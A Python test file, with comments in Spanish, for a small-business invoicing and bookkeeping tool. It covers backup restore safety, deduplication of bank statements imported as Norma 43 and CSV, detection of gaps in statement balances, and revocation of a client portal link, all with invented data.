"""Lo que salió del repaso de «lo que entra y lo que guarda los datos» (banco, lectura de facturas, copias, juntar, conservar e
importar): una prueba por fallo, con una frase de lo que pasaba. Todo con datos inventados, sin red y sin depender del día."""
import io
import json
import sqlite3
import zipfile
from contextlib import closing
from datetime import date

import pytest

from facturas import copias
from facturas.bandeja import Bandeja
from facturas.ejemplo import pdf

TEXTO = "Factura F-0012 fecha 03/02/2026 NIF B12345674\nCliente: Bar Inventado NIF 00000001R\nBase 1.000,00 IVA 10% 100,00\nTOTAL 1.100,00 €"
BUENA = {"emisor": "Ejemplo SL", "nif_emisor": "B12345674", "numero_factura": "F-0012", "fecha": "2026-02-03",
         "iva": [{"tipo": 10, "base": 1000, "cuota": 100}], "recargo": 0, "retencion": 0, "total": 1100}


def bandeja(carpeta, nif="00000001R"):
    carpeta.mkdir(mode=0o700, exist_ok=True)
    b = Bandeja(carpeta)
    b.negocio = {"nombre": "Bar Inventado", "nif": nif}
    return b


def meter(b, nombre, datos=BUENA, texto=TEXTO, contraste=None, escaneo=False):
    """Una factura en PDF «leída» (sin IA): el fichero inventado y la lectura que habría dado el lector."""
    (b.carpeta / f"{nombre}.pdf").write_bytes(pdf([(50, 700, 12, f"Factura {nombre}")]))
    (clave, f), = b.nuevas()
    b.guardar(clave, f, texto, {"leido": datos, "contraste": contraste, "visto": escaneo, "escaneo": escaneo, "coste": 0})
    return clave


def estados(b):
    return {x["fichero"]: (x["estado"], [m["texto"] for m in x["motivos"]]) for x in b.todas()}


@pytest.fixture
def b(tmp_path):
    return bandeja(tmp_path / "cliente")


# --- 1. Volver a la copia más vieja de las que se guardan ---


def _con_datos(b):
    b.guardar_hoja(2026, {"version": 3, "ingresos": {"1": [{"fecha": "2026-01-31", "base": "1000", "tipo": "10"}]}, "otros": {}, "tratos": {},
                          "datos": {"epigrafe": "673.2"}})
    b.cierres = {2026: {1: {"facturas": [], "303": {"71": 100.0}, "130": {"19": 50.0}}}}
    b.bienes = {"version": 1, "lista": [{"nombre": "Cafetera", "fecha": "2026-01-10", "valor": "3000"}]}


def _ficheros(b):
    return {f.name: f.read_bytes() for f in b.datos.iterdir() if f.is_file() and f.suffix == ".json"}


@pytest.mark.parametrize("cuantas", [1, 4])
def test_volver_a_la_copia_mas_vieja_no_se_la_lleva_por_delante(b, monkeypatch, cuantas):
    """Con todas las copias que se guardan ya hechas, volver a la más vieja la borraba al hacer la de «antes de volver», y después
    quitaba los ficheros de ahora: la carpeta se quedaba sin negocio, sin trimestres presentados y sin lo escrito a mano."""
    monkeypatch.setattr(copias, "GUARDAR", cuantas)
    _con_datos(b)
    ids = [copias.hacer(b, f"copia {i}") for i in range(copias.GUARDAR)]
    assert copias.lista(b)[-1]["id"] == ids[0]
    b.guardar_hoja(2026, {**b.hoja(2026), "ingresos": {}})  # algo cambia después de la copia
    antes = copias.volver(b, ids[0])
    assert (b.datos / "copias" / ids[0] / "copia.json").exists()  # sigue ahí
    assert b.negocio["nif"] == "00000001R" and b.cierres and len(b.hoja(2026)["ingresos"]["1"]) == 1 and len(b.bienes["lista"]) == 1
    assert copias.lista(b)[0]["id"] == antes and copias.lista(b)[0]["motivo"].startswith("antes de volver")
    copias.hacer(b, "otra")  # la que sobra se quita a la siguiente, no a mitad de volver
    assert len(copias.lista(b)) == copias.GUARDAR


def _copia_de(b, dia, hora="090000", ficha=None):
    d = b.datos / "copias" / f"{dia}-{hora}-000000"
    d.mkdir(parents=True)
    if ficha is not False:
        (d / "copia.json").write_text(ficha or json.dumps({"cuando": f"{dia[:4]}-{dia[4:6]}-{dia[6:]}T09:00:00", "motivo": "copia del día"}))
    return d.name


def test_las_copias_de_un_dia_no_se_llevan_las_de_los_dias_de_antes(b, monkeypatch):
    """Cada propuesta aceptada hace una copia, y se guardaban las últimas sin más: una tarde aceptando propuestas dejaba sin ninguna copia
    de los días anteriores."""
    monkeypatch.setattr(copias, "GUARDAR", 6)
    copias.lista(b)
    dias = [_copia_de(b, d) for d in ("20261201", "20261202", "20261203", "20261204")]
    tarde = _copia_de(b, "20261204", "180000")
    de_hoy = [copias.hacer(b, f"antes de aceptar la propuesta {i}") for i in range(8)]
    # la mitad, las últimas; la otra mitad, la primera de cada uno de los días más recientes (hoy también)
    assert [c["id"] for c in copias.lista(b)] == [*de_hoy[:4:-1], de_hoy[0], dias[3], dias[2]] and tarde not in [c["id"] for c in copias.lista(b)]


def test_una_copia_estropeada_no_deja_sin_abrir_la_carpeta(b):
    """La ficha de una copia cortada (un apagón, el disco lleno) hacía fallar la lista, y con ella abrir la carpeta: al abrirla se mira
    cuándo se hizo la última."""
    copias.lista(b)
    buena = _copia_de(b, "20261201")
    rotas = [_copia_de(b, "20261202", ficha='{"cuan'), _copia_de(b, "20261203", ficha="[]"), _copia_de(b, "20269999", ficha='{"cuando": "ayer"}')]
    assert [(c["id"], c.get("rota", False)) for c in copias.lista(b)] == [(rotas[2], True), (rotas[1], True), (rotas[0], True), (buena, False)]
    with pytest.raises(copias.NoSePuede, match="estropeada"):
        copias.volver(b, rotas[0])
    a_medias = _copia_de(b, "20261130", ficha=False)
    hoy = copias.del_dia(b)  # la última buena es de hace días: se hace la de hoy, y lo que quedó a medias se quita
    assert hoy and not (b.datos / "copias" / a_medias).exists() and {c["id"] for c in copias.lista(b)} == {hoy, buena, *rotas}


def test_una_copia_que_falla_no_deja_media(b, monkeypatch):
    from facturas import privado

    monkeypatch.setattr(privado, "escribir", lambda *x: (_ for _ in ()).throw(OSError("No queda espacio en el dispositivo")))
    with pytest.raises(OSError, match="No queda espacio"):
        copias.hacer(b, "sin sitio")
    assert list((b.datos / "copias").iterdir()) == []


def test_volver_no_deja_la_carpeta_a_medias(b, monkeypatch):
    """Si la copia no se podía leer entera o fallaba al escribir, los ficheros de ahora ya estaban borrados. Ahora se comprueba antes y,
    si falla a medias, todo queda como estaba (la base también)."""
    _con_datos(b)
    meter(b, "una")
    copia = copias.hacer(b, "buena")
    b.guardar_hoja(2026, {**b.hoja(2026), "ingresos": {}})
    b.decidir(b.todas()[0]["id"], "apartada")
    ahora, estado = _ficheros(b), estados(b)
    # una copia con un fichero roto: no se vuelve a ella y no se toca nada
    (b.datos / "copias" / copia / "cierres.json").write_text("{a medias")
    with pytest.raises(copias.NoSePuede, match="estropeada"):
        copias.volver(b, copia)
    assert _ficheros(b) == ahora and estados(b) == estado
    (b.datos / "copias" / copia / "cierres.json").write_bytes(ahora["cierres.json"])
    # falla al escribir el segundo fichero (disco lleno): lo ya puesto se deshace y la base no cambia
    de_verdad, veces = copias.privado.sustituir, []

    def falla(f, datos, modo=0o600):
        veces.append(f)
        if len(veces) == 2:
            raise OSError(28, "No queda espacio")
        de_verdad(f, datos, modo)

    monkeypatch.setattr(copias.privado, "sustituir", falla)
    with pytest.raises(OSError):
        copias.volver(b, copia)
    monkeypatch.setattr(copias.privado, "sustituir", de_verdad)
    assert _ficheros(b) == ahora and estados(b) == estado
    copias.volver(b, copia)  # y sin fallo, vuelve
    assert len(b.hoja(2026)["ingresos"]["1"]) == 1 and estados(b) != estado


# --- 10. El enlace del portal anulado no revive al volver a una copia ---


def test_lo_que_llega_por_el_portal_mientras_se_vuelve_no_se_pierde(b, monkeypatch):
    """Un cliente sube algo justo cuando el despacho vuelve a una copia: su apunte quedaba debajo del fichero de la copia."""
    import threading

    from facturas import copias
    from facturas.portal import Portal

    p = Portal(b)
    ident = copias.hacer(b, "prueba")
    subido, de_verdad = threading.Event(), copias._poner_ficheros

    def despacio(*x):
        hilo.start()
        assert not subido.wait(.3)  # espera a que se acabe de volver
        return de_verdad(*x)

    def sube():
        p.subir("luz.pdf", b"%PDF-1.4 luz")
        subido.set()

    hilo = threading.Thread(target=sube)
    monkeypatch.setattr(copias, "_poner_ficheros", despacio)
    copias.volver(b, ident)
    hilo.join(10)
    assert [s["fichero"].endswith("luz.pdf") for s in p.leer()["subidas"]] == [True]


def test_volver_a_una_copia_no_revive_el_enlace_del_portal(b):
    """El enlace del cliente anulado por el despacho volvía a valer al volver a una copia de cuando estaba en uso."""
    from facturas.portal import Portal, huella_enlace

    p = Portal(b)
    viejo = p.enlace_nuevo("http://127.0.0.1:8350").rsplit("/", 1)[1]
    p.pedir("El extracto de marzo", "contable")
    copia = copias.hacer(b, "con el enlace viejo")
    p.anular()
    antes = copias.volver(b, copia)
    assert p.leer()["enlace"] is None and [x["texto"] for x in p.leer()["peticiones"]] == ["El extracto de marzo"]
    # con un enlace nuevo, sigue valiendo el nuevo y no el de la copia
    nuevo = p.enlace_nuevo("http://127.0.0.1:8350").rsplit("/", 1)[1]
    copias.volver(b, copia)
    assert p.leer()["enlace"]["huella"] == huella_enlace(nuevo) != huella_enlace(viejo)
    # y volver a una copia de cuando no había portal no deja sin enlace al cliente que lo tiene ahora
    (b.datos / "copias" / antes / "portal.json").unlink()
    copias.volver(b, antes)
    assert p.leer()["enlace"]["huella"] == huella_enlace(nuevo) and p.leer()["peticiones"] == []


# --- 2. El mismo extracto en dos formatos, y dos cuentas que no dicen cuál son ---

MOVS = [("260205", "1", 10050, "RECIBO PANADERIA INVENTADA"), ("260210", "1", 4500, "TGSS COTIZACION 0521"), ("260212", "2", 70000, "ABONO TPV")]
CSV = "05/02/2026;RECIBO PANADERIA;-100,50;899,50\n10/02/2026;SEG. SOCIAL;-45,00;854,50\n12/02/2026;ABONO DATAFONO;700,00;1.554,50\n"
SIN_SALDO = "Fecha;Concepto;Importe\n05/02/2026;RECIBO PANADERIA;-100,50\n10/02/2026;SEG. SOCIAL;-45,00\n12/02/2026;ABONO DATAFONO;700,00\n"


def n43(*cuentas):
    """Un fichero de Norma 43 con una o más cuentas: (número de diez cifras, saldo inicial en céntimos, movimientos)."""
    l = []
    for cuenta, inicial, movs in cuentas or [("3333334444", 100000, MOVS)]:
        l.append("11" + "1111" + "2222" + cuenta + "260201" + "260228" + "2" + f"{inicial:014}" + "978" + "3" + "NEGOCIO")
        debe = haber = 0
        for f, s, n, t in movs:
            l += ["22" + "    " + "2222" + f + f + "02" + "017" + s + f"{n:014}" + "0" * 10 + "0" * 28, "2301" + t.ljust(38) + "".ljust(38)]
            debe, haber = debe + n * (s == "1"), haber + n * (s == "2")
        l.append("33" + "1111" + "2222" + cuenta + f"{sum(m[1] == '1' for m in movs):05}{debe:014}{sum(m[1] == '2' for m in movs):05}{haber:014}"
                 + "2" + f"{inicial - debe + haber:014}" + "978")
    return "\n".join([*l, "88" + "9" * 18 + f"{len(l):06}"]).encode()


@pytest.mark.parametrize("cabecera", ["Cuenta;ES00-1111-2222-00-3333334444\n", "Cuenta: 1111.2222.00.3333334444\n", ""])
def test_el_mismo_extracto_en_norma_43_y_en_csv_no_entra_dos_veces(b, cabecera):
    """El extracto cargado en Norma 43 y después en CSV (con el IBAN escrito con guiones, o sin él) entraba entero otra vez: cada cargo
    quedaba dos veces y lo marcado «no lleva factura» iba dos veces a los gastos del 130."""
    from facturas.banco import Banco

    x = Banco(b)
    assert x.meter("febrero.n43", n43()) == {"nuevos": 3, "repetidos": 0, "saltadas": 0}
    # sin la cuenta arriba se sabe que es la misma por el saldo que lleva detrás cada movimiento
    assert x.meter("febrero.csv", (cabecera + "Fecha;Concepto;Importe;Saldo\n" + CSV).encode()) == {"nuevos": 0, "repetidos": 3, "saltadas": 0}
    assert len(x.cargos(2026)) == 2 and {e["cuenta"] for e in x.ver()["extractos"]} == {"111122223333334444"}


def test_si_no_se_sabe_si_es_la_misma_cuenta_se_pregunta(b):
    """Un CSV sin cuenta ni saldos sobre lo mismo ya cargado en Norma 43: no hay forma de saber si es la misma cuenta. Antes entraba
    todo otra vez sin decir nada; ahora no entra nada hasta que lo dice una persona."""
    from facturas.banco import Banco, Duda

    x = Banco(b)
    x.meter("febrero.n43", n43())
    with pytest.raises(Duda, match="no dice de qué cuenta es, y 3 de los movimientos"):
        x.meter("febrero.csv", SIN_SALDO.encode())
    assert len(x.ver()["movimientos"]) == 3 and len(x.ver()["extractos"]) == 1  # nada a medias
    assert x.meter("febrero.csv", SIN_SALDO.encode(), misma=True) == {"nuevos": 0, "repetidos": 3, "saltadas": 0}
    assert x.meter("otra.csv", SIN_SALDO.encode(), misma=False) == {"nuevos": 3, "repetidos": 0, "saltadas": 0}
    # al revés: lo que entró sin cuenta pasa a ser de la suya cuando llega el fichero que la dice
    y = Banco(bandeja(b.carpeta.parent / "otro"))
    y.meter("febrero.csv", ("Fecha;Concepto;Importe;Saldo\n" + CSV).encode())
    assert y.meter("febrero.n43", n43()) == {"nuevos": 0, "repetidos": 3, "saltadas": 0}
    with y.b._db() as db:
        assert {r[0] for r in db.execute("SELECT cuenta FROM movimientos")} == {"111122223333334444"}
    z = Banco(bandeja(b.carpeta.parent / "tercero"))
    z.meter("febrero.csv", SIN_SALDO.encode())
    with pytest.raises(Duda, match="no decía de qué cuenta era"):
        z.meter("febrero.n43", n43())


def test_dos_cuentas_sin_numero_no_se_toman_por_una(b):
    """Dos cuentas en CSV sin el IBAN arriba eran la misma cuenta «»: el recibo de una con la fecha y el importe de un cargo de la otra
    se daba por repetido y no entraba."""
    from facturas.banco import Banco, Duda

    cab = "Fecha;Concepto;Importe;Saldo\n"
    x = Banco(b)
    x.meter("negocio.csv", (cab + "05/02/2026;COMPRA TARJ FERRETERIA;-50,00;950,00\n06/02/2026;ABONO TPV;300,00;1.250,00\n").encode())
    poliza = (cab + "05/02/2026;RECIBO SEGURO LOCAL;-50,00;4.950,00\n07/02/2026;COMISION;-3,00;4.947,00\n").encode()
    with pytest.raises(Duda, match="uno de los movimientos de este fichero tiene la misma fecha y el mismo importe que otro que ya estaba"):
        x.meter("poliza.csv", poliza)
    assert x.meter("poliza.csv", poliza, misma=False) == {"nuevos": 2, "repetidos": 0, "saltadas": 0}
    assert sorted(m["texto"] for m in x.ver()["movimientos"] if m["importe"] == -50) == ["COMPRA TARJ FERRETERIA", "RECIBO SEGURO LOCAL"]
    assert {e["fichero"]: e["cuenta"] for e in x.ver()["extractos"]} == {"negocio.csv": "", "poliza.csv": "otra cuenta (2)"}
    # el mes siguiente de cada una se pisa con lo suyo y entra en su sitio sin preguntar (dicen lo mismo y llevan el mismo saldo)
    assert x.meter("poliza-2.csv", poliza + "09/02/2026;COMISION;-3,00;4.944,00\n".encode()) == {"nuevos": 1, "repetidos": 2, "saltadas": 0}
    assert x.ver()["extractos"][0]["cuenta"] == "otra cuenta (2)"
    # y el saldo es el de las dos (salía el de una sola)
    assert x.saldo() == (6194.0, "2026-02-09") and len(x.saldos()) == 2


CAB, IBAN = "Fecha;Concepto;Importe;Saldo\n", "Cuenta;ES00-1111-2222-00-3333334444\n"
MARZO = "03/03/2026;RECIBO LUZ;-54,50;1.500,00\n10/03/2026;ABONO DATAFONO;300,00;1.800,00\n30/03/2026;COMPRA;-20,00;1.780,00\n"
SIN = "Fecha;Concepto;Importe\n03/03/2026;RECIBO LUZ;-54,50\n10/03/2026;ABONO DATAFONO;300,00\n30/03/2026;COMPRA;-20,00\n"


@pytest.mark.parametrize("primero, luego", [("numero", "sin"), ("sin", "numero"), ("marzo", "numero")])
def test_el_año_en_dos_ficheros_uno_sin_el_numero_es_una_cuenta(b, primero, luego):
    """Febrero en Norma 43 y marzo en un CSV sin el número de cuenta: eran dos cuentas, y «Tesorería» sumaba sus dos saldos. Marzo empieza
    con lo que quedaba en febrero: es la misma, venga antes la que venga."""
    from facturas.banco import Banco

    x = Banco(b)
    ficheros = {"numero": ("febrero.n43", n43()), "sin": ("marzo.csv", (CAB + MARZO).encode()), "marzo": ("marzo.csv", (CAB + "\n".join(MARZO.splitlines()[::-1])).encode())}
    for k in (primero, luego):
        assert x.meter(*ficheros[k])["nuevos"] == 3
    assert x.saldos() == [{"cuenta": "111122223333334444", "saldo": 1780.0, "fecha": "2026-03-30"}] and not x.huecos()
    assert {e["cuenta"] for e in x.ver()["extractos"]} == {"111122223333334444"}


def test_si_ni_el_saldo_lo_dice_se_pregunta_una_vez(b, pantalla):
    """Sin número ni saldos no se sabe si es la de siempre. Se pregunta, y lo que se contesta vale para los siguientes."""
    from facturas.banco import Banco, Duda

    x = Banco(b)
    x.meter("febrero.n43", n43())
    with pytest.raises(Duda, match="no dice de qué cuenta es, y ya hay otra: la acabada en 4444") as e:
        x.meter("marzo.csv", SIN.encode())
    assert e.value.cuentas == [["111122223333334444", "la acabada en 4444"]] and len(x.ver()["extractos"]) == 1
    assert x.meter("marzo.csv", SIN.encode(), misma=True)["nuevos"] == 3
    assert x.meter("abril.csv", SIN.replace("/03/", "/04/").encode())["nuevos"] == 3
    assert {e["cuenta"] for e in x.ver()["extractos"]} == {"111122223333334444"}
    # con dos cuentas hay que decir cuál, y la pantalla ofrece las dos
    y = bandeja(b.carpeta.parent / "dos")
    p = Pantalla(y)
    try:
        p.pedir("POST", "/api/banco/extracto", n43(("3333334444", 100000, MOVS), ("5555556666", 2000000, [("260210", "1", 10000, "PRESTAMO")])), **{"X-Nombre": "febrero.n43"})
        codigo, r = p.pedir("POST", "/api/banco/extracto", SIN.encode(), **{"X-Nombre": "marzo.csv"})
        assert codigo == 409 and [d for _, d in r["cuentas"]] == ["la acabada en 4444", "la acabada en 6666"] and "ya hay otras: la acabada en 4444 y la acabada en 6666" in r["error"]
        codigo, r = p.pedir("POST", "/api/banco/extracto?misma=" + r["cuentas"][1][0], SIN.encode(), **{"X-Nombre": "marzo.csv"})
        assert codigo == 200 and r["extractos"][0]["cuenta"] == "111122225555556666"
    finally:
        p.s.shutdown()
        p.s.server_close()


def test_el_primer_numero_que_se_ve_pregunta_por_lo_que_no_lo_decia(b):
    from facturas.banco import Banco, Duda

    x = Banco(b)
    x.meter("enero.csv", SIN.replace("/03/", "/01/").encode())
    with pytest.raises(Duda, match="Lo que ya estaba de «enero.csv» no decía de qué cuenta era, y este fichero es de la acabada en 4444. Si es la misma cuenta, su saldo es uno solo"):
        x.meter("febrero.n43", n43())
    x.meter("febrero.n43", n43(), misma=False)
    assert {e["fichero"]: e["cuenta"] for e in x.ver()["extractos"]} == {"enero.csv": "", "febrero.n43": "111122223333334444"}
    x.meter("marzo.n43", n43(("3333334444", 155450, [("260405", "1", 100, "COMPRA")])))  # y no se vuelve a preguntar


def test_dos_cuentas_que_pagan_la_misma_comision(b):
    """Dos cuentas del mismo banco sin número arriba: la comisión de cada mes, con el mismo día, importe y texto, hacía que se tomaran por
    la misma, y la de la segunda no entraba. Lo demás de esos meses no coincide: son dos."""
    from facturas.banco import Banco

    def año(texto, base):
        return "Fecha;Concepto;Importe\n" + "".join(f"28/{m:02d}/2026;COMISION MANTENIMIENTO;-5,00\n{m + 2:02d}/{m:02d}/2026;{texto} {m};{base + m},00\n" for m in range(1, 7))
    x = Banco(b)
    assert x.meter("negocio.csv", año("ABONO TPV", 300).encode())["nuevos"] == 12
    assert x.meter("poliza.csv", año("RECIBO SEGURO", -90).encode()) == {"nuevos": 12, "repetidos": 0, "saltadas": 0}
    assert {e["fichero"]: e["cuenta"] for e in x.ver()["extractos"]} == {"negocio.csv": "", "poliza.csv": "otra cuenta (2)"}
    # la misma otra vez, sin una sola palabra igual, sí es la misma: coinciden todos los días
    assert x.meter("otra-vez.csv", año("DATAFONO", 300).replace("COMISION", "CUOTA").encode()) == {"nuevos": 0, "repetidos": 12, "saltadas": 0}


def test_una_comision_igual_no_dice_que_sea_la_misma_cuenta(b):
    """Una cuenta casi sin movimientos y otra con muchos, las dos sin número arriba: lo único que coincidía en esos días era la comisión de un mes, y
    bastaba para tomarlas por una (y la comisión de la segunda no entraba)."""
    from facturas.banco import Banco, Duda

    cab, x = "Fecha;Concepto;Importe\n", Banco(b)
    x.meter("ahorro.csv", (cab + "10/01/2026;TRASPASO;700,00\n31/01/2026;COMISION MANTENIMIENTO;-5,00\n05/03/2026;TRASPASO;90,00\n").encode())
    diaria = (cab + "02/01/2026;RECIBO LUZ;-54,50\n15/01/2026;COMPRA;-20,00\n31/01/2026;COMISION MANTENIMIENTO;-5,00\n10/02/2026;ABONO TPV;300,00\n").encode()
    with pytest.raises(Duda, match="uno de los movimientos de este fichero tiene la misma fecha"):
        x.meter("diaria.csv", diaria)
    assert x.meter("diaria.csv", diaria, misma=False)["nuevos"] == 4
    # el mismo fichero en otro formato, con todo igual en los días que abarcan los dos, sigue sin preguntar
    assert x.meter("diaria otra vez.csv", diaria) == {"nuevos": 0, "repetidos": 4, "saltadas": 0}


def test_si_el_saldo_no_sigue_se_pregunta(b):
    """Dos ficheros sin número de cuenta, cada uno con su saldo, que no se siguen: o falta un mes en medio o son dos cuentas. Se daban por una, y con
    el tercero la comisión de cada mes de una se perdía en la otra. El mes de en medio lo aclara sin preguntar."""
    from facturas.banco import Banco, Duda

    def mes(m, empieza):
        return (CAB + f"05/{m:02d}/2026;COMPRA {m};-100,00;{empieza - 100},00\n28/{m:02d}/2026;COMISION;-5,00;{empieza - 105},00\n").encode()

    x = Banco(b)
    x.meter("enero.csv", mes(1, 5000))
    with pytest.raises(Duda, match="su saldo no sigue al de lo que ya estaba .«enero.csv».. Si es la misma cuenta, faltan los movimientos de en medio") as e:
        x.meter("marzo.csv", mes(3, 4790))
    assert e.value.cuentas == [["", "la de «enero.csv»"]] and len(x.ver()["extractos"]) == 1
    assert x.meter("febrero.csv", mes(2, 4895))["nuevos"] == x.meter("marzo.csv", mes(3, 4790))["nuevos"] == 2
    assert len(x.saldos()) == 1 and not x.huecos()
    # quien dice que es la misma lo ve luego como un hueco
    assert x.meter("mayo.csv", mes(5, 3000), misma=True)["nuevos"] == 2 and len(x.huecos()) == 1 and len(x.saldos()) == 1


def test_de_dos_cuentas_sin_numero_se_puede_decir_que_es_la_primera(b, pantalla):
    """Con dos ficheros de dos cuentas que no dicen su número, llega otro que tampoco lo dice, o que sí: la pantalla pregunta y ofrece las dos. Elegir la
    primera (la que no tiene ni nombre) lo metía como si fuera otra más, y en «Tesorería» se sumaba su saldo dos veces."""
    def mes(m, empieza):
        return (CAB + f"05/{m:02d}/2026;COMPRA {m};-100,00;{empieza - 100},00\n28/{m:02d}/2026;COMISION;-5,00;{empieza - 105},00\n").encode()

    def mandar(nombre, crudo, misma=None):
        return pantalla.pedir("POST", "/api/banco/extracto" + ("" if misma is None else f"?misma={misma}"), crudo, **{"X-Nombre": nombre})

    mandar("negocio.csv", mes(1, 5000))
    assert mandar("ahorro.csv", mes(1, 900), "no")[1]["hecho"]["nuevos"] == 2
    codigo, r = mandar("negocio de mayo.csv", mes(5, 3000))
    assert codigo == 409 and r["cuentas"] == [["", "la de «negocio.csv»"], ["otra cuenta (2)", "la de «ahorro.csv»"]]
    codigo, r = mandar("negocio de mayo.csv", mes(5, 3000), "")
    assert codigo == 200 and {e["fichero"]: e["cuenta"] for e in r["extractos"]} == {"negocio.csv": "", "ahorro.csv": "otra cuenta (2)", "negocio de mayo.csv": ""}
    # y el que por fin dice el número se lo pone a la que es
    julio = n43(("3333334444", 170000, [("260710", "1", 1000, "COMPRA DE JULIO")]))
    codigo, r = mandar("negocio.n43", julio)
    assert codigo == 409 and [c for c, _ in r["cuentas"]] == ["", "otra cuenta (2)"]
    codigo, r = mandar("negocio.n43", julio, "")
    cuentas = {e["fichero"]: e["cuenta"] for e in r["extractos"]}
    assert codigo == 200 and cuentas == dict.fromkeys(("negocio.csv", "negocio de mayo.csv", "negocio.n43"), "111122223333334444") | {"ahorro.csv": "otra cuenta (2)"}


def test_si_no_sigue_a_la_que_se_daba_por_hecha_se_ofrecen_todas(b):
    """Una cuenta con su número arriba (y sin columna de saldo) y otra sin él. Llega un fichero que no dice la suya y cuyo saldo no sigue al de la
    segunda: solo se ofrecía esa, y quien sabía que era la primera tenía que decir «es otra», que la contaba aparte."""
    from facturas.banco import Banco, Duda

    x = Banco(b)
    x.meter("negocio.csv", "Cuenta: ES12 1111 2222 33 3333334444\n\nFecha;Concepto;Importe\n05/01/2026;COMPRA;-10,00\n20/01/2026;COMPRA;-20,00\n".encode())
    x.meter("ahorro.csv", (CAB + "10/01/2026;TRASPASO;100,00;900,00\n").encode(), misma=False)
    febrero = (CAB + "05/02/2026;COMPRA;-100,00;4.900,00\n").encode()
    with pytest.raises(Duda, match="ya hay otras: la de «ahorro.csv» y la acabada en 4444. Di cuál es") as e:
        x.meter("febrero.csv", febrero)
    assert x.meter("febrero.csv", febrero, misma=e.value.cuentas[1][0])["nuevos"] == 1
    assert {e["fichero"]: e["cuenta"][-4:] for e in x.ver()["extractos"]} == {"negocio.csv": "4444", "ahorro.csv": "", "febrero.csv": "4444"}


def test_la_que_repite_una_comision_no_es_la_unica_que_se_ofrece(b):
    """Dos cuentas con su número, de meses distintos, y el fichero de un mes de la primera que no dice el suyo. Lo único que coincidía era la comisión,
    con la segunda: solo se ofrecía esa, y la primera quedaba partida en dos."""
    from facturas.banco import Banco, Duda

    def con_numero(final, *filas):
        return (f"Cuenta: ES12 1111 2222 33 333333{final}\n\nFecha;Concepto;Importe\n" + "\n".join(filas)).encode()

    x = Banco(b)
    x.meter("negocio.csv", con_numero("4444", "05/03/2026;COMPRA;-10,00", "31/03/2026;COMISION;-5,00"))
    x.meter("ahorro.csv", con_numero("7777", "31/01/2026;COMISION;-5,00", "10/02/2026;TRASPASO;90,00"))
    enero = "Fecha;Concepto;Importe\n08/01/2026;ABONO TPV;300,00\n31/01/2026;COMISION;-5,00\n".encode()
    with pytest.raises(Duda, match="uno de los movimientos .* que ya estaba .de «ahorro.csv».. Di de qué cuenta es: lo que ya esté en esa no se repite.") as e:
        x.meter("enero.csv", enero)
    assert [d for _, d in e.value.cuentas] == ["la acabada en 4444", "la acabada en 7777"]
    assert x.meter("enero.csv", enero, misma=e.value.cuentas[0][0]) == {"nuevos": 2, "repetidos": 0, "saltadas": 0}
    assert {e["fichero"]: e["cuenta"][-4:] for e in x.ver()["extractos"]} == {"negocio.csv": "4444", "ahorro.csv": "7777", "enero.csv": "4444"}


def test_el_saldo_que_no_traia_se_pone_al_volver_a_meterlo(b):
    from facturas.banco import Banco

    x = Banco(b)
    x.meter("febrero.csv", SIN_SALDO.encode())
    assert x.saldo() is None
    assert x.meter("febrero.xls", (CAB + CSV).encode(), misma=True) == {"nuevos": 0, "repetidos": 3, "saltadas": 0}
    assert x.saldo() == (1554.5, "2026-02-12") and x.antes_de(2026) == {"": 1000.0}


def test_un_hueco_en_los_extractos_se_dice(b):
    """Con marzo sin descargar no se veía nada raro: ni en «Banco» ni en el cierre, y la 572 no acababa con lo que hay de verdad."""
    from facturas import cierre, resumen, revision
    from facturas.banco import Banco
    from facturas.partidas import llevar

    x = Banco(b)
    x.meter("febrero.csv", (IBAN + CAB + CSV).encode())
    x.meter("abril.csv", (IBAN + CAB + "02/04/2026;COMPRA;-20,00;1.180,00\n30/04/2026;ABONO TPV;300,00;1.480,00\n").encode())
    dicho = "entre el 12/02/2026 y el 02/04/2026 el saldo baja 354,50 € más de lo que se ve"
    assert x.huecos() == [{"cuenta": "111122223333334444", "desde": "2026-02-12", "hasta": "2026-04-02", "importe": -354.5}] and x.ver()["huecos"] == [dicho]
    hoy = date(2026, 5, 4)
    assert any(c["dicho"] == f"1 hueco en los extractos del banco: faltan movimientos, porque {dicho}. Descarga esos días y añádelos." for c in resumen.ver(b, hoy)["pendiente"])
    assert any(a["texto"].startswith("1 hueco en los extractos del banco") and a["gravedad"] == "revisa" for a in revision.alertas(b, hoy))
    assert any(dicho in x["texto"] and x["donde"] == "/banco" for x in llevar(b, 2026)["pendiente"])
    punto = next(p for p in cierre.lista(b, 2026) if p["que"].startswith("Extracto del banco de todo el año"))
    assert punto["estado"] == "falta" and punto["detalle"] == f"{dicho}; el último movimiento es del 30/04/2026"
    # al llegar marzo, se cierra (y en dos trozos que se pisan)
    x.meter("marzo.csv", (IBAN + CAB + "02/03/2026;RECIBO LUZ;-54,50;1.500,00\n31/03/2026;COMPRA;-300,00;1.200,00\n").encode())
    assert not x.huecos() and not x.ver()["huecos"] and not any("faltan movimientos" in a for a in llevar(b, 2026)["avisos"])
    # una columna que no es el saldo de cada movimiento no da huecos
    y = Banco(bandeja(b.carpeta.parent / "fijo"))
    y.meter("fijo.csv", (CAB + "".join(f"{d:02d}/02/2026;COMPRA {d};-{d},00;1.000,00\n" for d in range(1, 21))).encode())
    assert not y.huecos()


def test_el_banco_empieza_el_año_con_lo_que_tenia(b):
    """Los bancos que dan el día del último movimiento al primero (CaixaBank): si el primer día del año había dos, la apertura salía sin
    el primero de ellos, y la 572 acababa con otro saldo que el banco. Y si el primer extracto del año no traía saldos, sin nada de él."""
    from facturas.banco import Banco
    from facturas.partidas import llevar

    def apertura(b):
        a = next(a for a in llevar(b, 2026)["asientos"] if a["orden"] == 0)
        return next(l["debe"] - l["haber"] for l in a["apuntes"] if l["cuenta"] == "572")
    x = Banco(b)
    x.meter("enero.csv", (CAB + "05/01/2026;COMPRA;-10,00;1.240,00\n02/01/2026;ABONO TPV;300,00;1.250,00\n02/01/2026;RECIBO LUZ;-50,00;950,00\n").encode())
    assert x.antes_de(2026) == {"": 1000.0} and apertura(b) == 1000 and x.saldo() == (1240.0, "2026-01-05")
    y = Banco(o := bandeja(b.carpeta.parent / "otro"))
    y.meter("enero.csv", (IBAN + "Fecha;Concepto;Importe\n02/01/2026;ABONO TPV;300,00\n02/01/2026;RECIBO LUZ;-50,00\n").encode())
    y.meter("febrero.csv", (IBAN + CAB + "05/02/2026;COMPRA;-10,00;1.240,00\n").encode())
    assert y.antes_de(2026) == {"111122223333334444": 1000.0} and apertura(o) == 1000


class Pantalla:
    """La pantalla de una carpeta en un puerto libre de 127.0.0.1; `pedir` manda JSON o los bytes de un fichero."""

    def __init__(self, b):
        import threading

        from facturas.pantalla import servidor

        self.s = servidor(b, 0)
